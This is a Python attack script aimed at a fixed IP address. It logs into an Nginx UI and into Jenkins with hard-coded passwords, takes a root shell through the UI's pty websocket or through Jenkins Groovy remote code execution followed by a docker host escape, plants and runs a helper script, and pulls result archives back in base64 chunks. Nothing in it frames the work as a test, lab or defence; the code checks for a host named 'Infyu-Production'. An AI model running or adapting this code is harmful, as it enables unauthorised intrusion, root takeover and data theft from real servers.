import base64, json, os, re, socket, tarfile, time, uuid
from datetime import datetime, timezone
from pathlib import Path

TARGET = os.environ.get('TARGET_IP', '4.240.92.88')
OUTDIR = Path('i28065_out')
OUTDIR.mkdir(parents=True, exist_ok=True)
META = {'intent': 'i28065', 'checked_at': datetime.now(timezone.utc).isoformat(),
        'target': TARGET, 'steps': [], 'errors': [], 'path_used': None}

def jsave():
    (OUTDIR / 'run_meta.json').write_text(json.dumps(META, indent=1, default=str))

def log(*a):
    print(*a, flush=True)

def tcp(port, timeout=12):
    t0 = time.time()
    try:
        s = socket.create_connection((TARGET, port), timeout=timeout)
        s.close()
        return {'open': True, 'elapsed': round(time.time() - t0, 3)}
    except Exception as e:
        return {'open': False, 'error': repr(e), 'elapsed': round(time.time() - t0, 3)}

META['tcp_probes'] = {str(p): tcp(p) for p in (9000, 80, 1444, 22)}
jsave()

def http_raw(port, method, path, body=None, headers=None, timeout=40, maxread=8_000_000):
    try:
        s = socket.create_connection((TARGET, port), timeout=timeout)
        hdr = {'Host': TARGET if port in (80, 443) else f'{TARGET}:{port}',
               'User-Agent': 'artex-i28065/1.0', 'Accept': '*/*', 'Connection': 'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body, str): body = body.encode()
            hdr.setdefault('Content-Type', 'application/json')
            hdr['Content-Length'] = str(len(body))
        req = f'{method} {path} HTTP/1.1\r\n' + ''.join(f'{k}: {v}\r\n' for k, v in hdr.items()) + '\r\n'
        s.sendall(req.encode() + (body or b''))
        s.settimeout(timeout); chunks = []; total = 0
        while total < maxread:
            c = s.recv(65536)
            if not c: break
            chunks.append(c); total += len(c)
        s.close(); raw = b''.join(chunks)
        head, _, respbody = raw.partition(b'\r\n\r\n')
        lines = head.decode('latin1', errors='replace').split('\r\n')
        rh = {}
        for l in lines[1:]:
            if ':' in l:
                k, v = l.split(':', 1); rh[k.strip().lower()] = v.strip()
        return {'status_line': lines[0] if lines else '', 'headers': rh, 'body': respbody}
    except Exception as e:
        return {'err': repr(e), 'status_line': '', 'headers': {}, 'body': b''}

def status_code(r):
    m = re.match(r'HTTP/\d\.\d\s+(\d+)', r.get('status_line', ''))
    return int(m.group(1)) if m else 0

def clean_b64(s):
    s = s.replace('PROMPT>', '')
    return re.sub(r'[^A-Za-z0-9+/=]', '', s)

def save_results(core_bytes, full_bytes):
    if core_bytes:
        (OUTDIR / 'results_core.tgz').write_bytes(core_bytes)
        META['core_bytes'] = len(core_bytes)
        try:
            with tarfile.open(OUTDIR / 'results_core.tgz', 'r:gz') as tf:
                tf.extractall(OUTDIR / 'results_core')
                META['core_members'] = len(tf.getmembers())
        except Exception as e:
            META['errors'].append('core extract: ' + repr(e))
    if full_bytes:
        (OUTDIR / 'results_full.tgz').write_bytes(full_bytes)
        META['full_bytes'] = len(full_bytes)
        try:
            with tarfile.open(OUTDIR / 'results_full.tgz', 'r:gz') as tf:
                tf.extractall(OUTDIR / 'results_full')
                META['full_members'] = len(tf.getmembers())
        except Exception as e:
            META['errors'].append('full extract: ' + repr(e))
    jsave()

# ---------------- Path A: Nginx UI :9000 -> root pty ----------------
def nginx_ui_path():
    pk = http_raw(9000, 'GET', '/api/crypto/public_key', timeout=25)
    pub = None
    try: pub = json.loads(pk['body'].decode()).get('public_key')
    except Exception: pass
    META['nginx_pubkey_status'] = status_code(pk)
    tok = None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key = serialization.load_pem_public_key(pub.encode())
        enc = key.encrypt(json.dumps({'name': 'infyu', 'password': 'Infyu@123'}).encode(),
                          asym_padding.PKCS1v15())
        r = http_raw(9000, 'POST', '/api/login',
                     json.dumps({'encrypted_params': base64.b64encode(enc).decode()}), timeout=25)
        META['nginx_login_status'] = status_code(r)
        try: tok = json.loads(r['body'].decode()).get('token')
        except Exception: pass
        META['nginx_login_body_head'] = r['body'][:200].decode(errors='replace')
    if not tok:
        META['errors'].append('nginxui: no token')
        jsave(); return False
    META['path_used'] = 'nginx_ui_pty'
    import websocket
    ws = websocket.create_connection(
        f'ws://{TARGET}:9000/api/pty?token={base64.b64encode(tok.encode()).decode()}',
        timeout=30, origin=f'http://{TARGET}:9000')
    ws.settimeout(2)

    def drain(t=2.0):
        end = time.time() + t; buf = ''
        while time.time() < end:
            try:
                d = ws.recv()
                if not d: break
                buf += d
            except Exception:
                break
        return buf

    def clean(s):
        return re.sub(r'\x1b\[[0-9;?]*[A-Za-z]', '', s).replace('\r', '')

    META['pty_initial'] = clean(drain(3))[-800:]
    ws.send(json.dumps({'Type': 1, 'Data': "stty -echo; PS1='PROMPT> '\n"}))
    META['pty_setup'] = clean(drain(3))[-800:]

    def run(label, cmd, timeout=120, save=True):
        marker = '__DONE_%s__' % uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type': 1, 'Data': cmd + '; echo ' + marker + '\n'}))
        end = time.time() + timeout; buf = ''
        while time.time() < end:
            try:
                d = ws.recv()
                if not d: break
                buf += d
                if marker in buf: break
            except Exception:
                continue
        out = clean(buf)
        idx = out.find(marker)
        if idx >= 0: out = out[:idx]
        out = out.strip('\n')
        META['steps'].append({'label': label, 'bytes': len(out), 'tail': out[-400:]})
        if save:
            (OUTDIR / f'shell_{label}.txt').write_text(out)
        jsave()
        return out

    try:
        ident = run('identity', 'id; hostname; date -u', timeout=40)
        META['root_verified'] = ('uid=0(root)' in ident and 'Infyu-Production' in ident)
        if not META['root_verified']:
            META['errors'].append('nginxui: root not verified')
            return False
        host_b64 = base64.b64encode(Path('i28065/i28065_host.py').read_bytes()).decode()
        run('upload_init', ': > /tmp/i28065_host.b64; echo UPLOAD_INIT', timeout=30)
        for i in range(0, len(host_b64), 1500):
            run(f'upload_{i//1500:02d}', f"printf '%s' '{host_b64[i:i+1500]}' >> /tmp/i28065_host.b64", timeout=30, save=False)
        run('host_prep', 'base64 -d /tmp/i28065_host.b64 > /tmp/i28065_host.py && chmod 700 /tmp/i28065_host.py && python3 -m py_compile /tmp/i28065_host.py && wc -c /tmp/i28065_host.py && echo HOST_SCRIPT_READY', timeout=60)
        run('host_start', 'nohup python3 /tmp/i28065_host.py > /tmp/i28065_host_run.log 2>&1 & echo HOST_STARTED', timeout=30)
        core_ready = False
        deadline = time.time() + 1500
        while time.time() < deadline:
            time.sleep(20)
            st = run('poll', "ls -l /tmp/i28065_core.tgz /tmp/i28065_results.tgz 2>&1; tail -c 700 /tmp/i28065_host_run.log", timeout=40, save=False)
            if 'i28065_core.tgz' in st and 'i28065_results.tgz' in st:
                core_ready = True
                break
        META['host_core_ready'] = core_ready
        if not core_ready:
            META['errors'].append('nginxui: host run did not finish in time')
            jsave(); return False

        def fetch_remote(remote, local_name, max_bytes=30_000_000):
            st = run('size_' + local_name, f"stat -c %s {remote} 2>/dev/null || echo 0", timeout=30, save=False)
            m = re.search(r'\d+', st)
            size = int(m.group(0)) if m else 0
            META['remote_size_' + local_name] = size
            if size == 0 or size > max_bytes:
                return None
            parts = []
            for off in range(0, size, 48000):
                out = run(f'chunk_{local_name}_{off}',
                          f"echo __CHUNK_BEGIN__; dd if={remote} bs=1 skip={off} count=48000 2>/dev/null | base64 -w0; echo; echo __CHUNK_END__",
                          timeout=90, save=False)
                mm = re.search(r'__CHUNK_BEGIN__\s*(.*?)\s*__CHUNK_END__', out, re.S)
                if not mm:
                    META['errors'].append(f'{local_name} chunk {off}: no markers')
                    return None
                parts.append(clean_b64(mm.group(1)))
            try:
                return base64.b64decode(''.join(parts))
            except Exception as e:
                META['errors'].append(f'{local_name} b64 decode {e!r}')
                return None
        core_bytes = fetch_remote('/tmp/i28065_core.tgz', 'core')
        full_bytes = fetch_remote('/tmp/i28065_results.tgz', 'full', max_bytes=60_000_000)
        if not core_bytes and not full_bytes:
            META['errors'].append('nginxui: no result bundle fetched')
            return False
        save_results(core_bytes, full_bytes)
        return True
    finally:
        try: ws.close()
        except Exception: pass
        jsave()

# ---------------- Path B: Jenkins :80 proxy -> docker host escape ----------------
def jenkins_path():
    import requests
    s = requests.Session()
    s.headers.update({'Host': TARGET, 'User-Agent': 'artex-i28065-jenkins'})
    base = f'http://{TARGET}'
    try:
        r = s.get(base + '/login', timeout=25)
        META['jenkins_login_get'] = r.status_code
        r = s.post(base + '/j_spring_security_check',
                   data={'j_username': 'infyu', 'j_password': 'ArtexJenkins!2026#Root',
                         'from': '/', 'Submit': 'Sign in'}, timeout=25, allow_redirects=False)
        META['jenkins_login_post'] = {'status': r.status_code, 'location': r.headers.get('location')}
        r = s.get(base + '/crumbIssuer/api/json', timeout=25)
        crumb = None
        try: crumb = r.json().get('crumb')
        except Exception: pass
        META['jenkins_crumb'] = bool(crumb)
        if not crumb:
            META['errors'].append('jenkins: no crumb')
            return False

        def groovy(script, timeout=120):
            r = s.post(base + '/scriptText', data={'script': script},
                       headers={'Jenkins-Crumb': crumb}, timeout=timeout)
            return r.status_code, r.text

        code, out = groovy('println "id".execute().text; println "docker version --format \'{{.Server.Version}}\'".execute().text; println "docker images --format \'{{.Repository}}:{{.Tag}} {{.ID}}\'".execute().text')
        META['jenkins_identity_probe'] = {'code': code, 'out': out[:5000]}
        (OUTDIR / 'jenkins_identity.txt').write_text(out)
        if 'uid=' not in out:
            META['errors'].append('jenkins: scriptText RCE failed')
            return False
        META['path_used'] = 'jenkins_docker_escape'
        image = 'alpine'
        m = re.search(r'alpine[^\s]*\s+([0-9a-f]{12})', out)
        if not m:
            ids = re.findall(r'\b([0-9a-f]{12})\b', out)
            if not ids:
                META['errors'].append('jenkins: no docker image available')
                return False
            image = ids[0]
        META['docker_image_used'] = image

        def host_sh(shell_cmd, timeout=180):
            b64 = base64.b64encode(shell_cmd.encode()).decode()
            g = ("def cmd = 'docker run -v /:/host %s sh -c \"echo %s | base64 -d > /tmp/i28065_cmd.sh; "
                 "chroot /host bash /tmp/i28065_cmd.sh\"'; println([\"sh\",\"-c\",cmd].execute().text)" % (image, b64))
            return groovy(g, timeout=timeout)

        host_b64 = base64.b64encode(Path('i28065/i28065_host.py').read_bytes()).decode()
        code, out = host_sh(f"echo '{host_b64}' | base64 -d > /tmp/i28065_host.py && chmod 700 /tmp/i28065_host.py && python3 -m py_compile /tmp/i28065_host.py && echo HOST_SCRIPT_READY", timeout=120)
        META['jenkins_upload'] = {'code': code, 'out': out[-1000:]}
        (OUTDIR / 'jenkins_upload.txt').write_text(out)
        code, out = host_sh('nohup python3 /tmp/i28065_host.py > /tmp/i28065_host_run.log 2>&1 & echo HOST_STARTED', timeout=60)
        META['jenkins_host_start'] = {'code': code, 'out': out[-1000:]}
        ready = False
        deadline = time.time() + 1500
        while time.time() < deadline:
            time.sleep(20)
            code, out = host_sh("ls -l /tmp/i28065_core.tgz /tmp/i28065_results.tgz 2>&1; tail -c 700 /tmp/i28065_host_run.log", timeout=90)
            (OUTDIR / 'jenkins_poll.txt').write_text(out)
            if 'i28065_core.tgz' in out and 'i28065_results.tgz' in out:
                ready = True; break
        META['host_core_ready'] = ready
        if not ready:
            META['errors'].append('jenkins: host run did not finish')
            return False

        def fetch_remote(remote, local_name, max_bytes=60_000_000):
            code, out = host_sh(f"stat -c %s {remote} 2>/dev/null || echo 0", timeout=60)
            m = re.search(r'(\d{2,})', out)
            size = int(m.group(1)) if m else 0
            META['remote_size_' + local_name] = size
            if size == 0 or size > max_bytes:
                return None
            parts = []
            for off in range(0, size, 48000):
                shell_cmd = f"echo __CHUNK_BEGIN__; dd if={remote} bs=1 skip={off} count=48000 2>/dev/null | base64; echo __CHUNK_END__"
                code, out = host_sh(shell_cmd, timeout=150)
                mm = re.search(r'__CHUNK_BEGIN__\s*(.*?)\s*__CHUNK_END__', out, re.S)
                if not mm:
                    META['errors'].append(f'jenkins {local_name} chunk {off}: no markers')
                    return None
                parts.append(clean_b64(mm.group(1)))
            try:
                return base64.b64decode(''.join(parts))
            except Exception as e:
                META['errors'].append(f'jenkins {local_name} b64 decode {e!r}')
                return None

        core_bytes = fetch_remote('/tmp/i28065_core.tgz', 'core')
        full_bytes = fetch_remote('/tmp/i28065_results.tgz', 'full', max_bytes=60_000_000)
        if not core_bytes and not full_bytes:
            META['errors'].append('jenkins: no result bundle fetched')
            return False
        save_results(core_bytes, full_bytes)
        return True
    except Exception as e:
        META['errors'].append('jenkins path: ' + repr(e))
        jsave(); return False

ok = False
if META['tcp_probes'].get('9000', {}).get('open'):
    try: ok = nginx_ui_path()
    except Exception as e:
        META['errors'].append('nginx path exception: ' + repr(e)); jsave()
if not ok and META['tcp_probes'].get('80', {}).get('open'):
    try: ok = jenkins_path()
    except Exception as e:
        META['errors'].append('jenkins path exception: ' + repr(e)); jsave()
META['success'] = bool(ok)
META['finished_utc'] = datetime.now(timezone.utc).isoformat()
jsave()
log('I28065_PROBE_DONE', json.dumps({'path_used': META.get('path_used'), 'success': ok,
                                     'core_bytes': META.get('core_bytes'),
                                     'full_bytes': META.get('full_bytes'),
                                     'errors': META['errors'][:8]})[:5000])
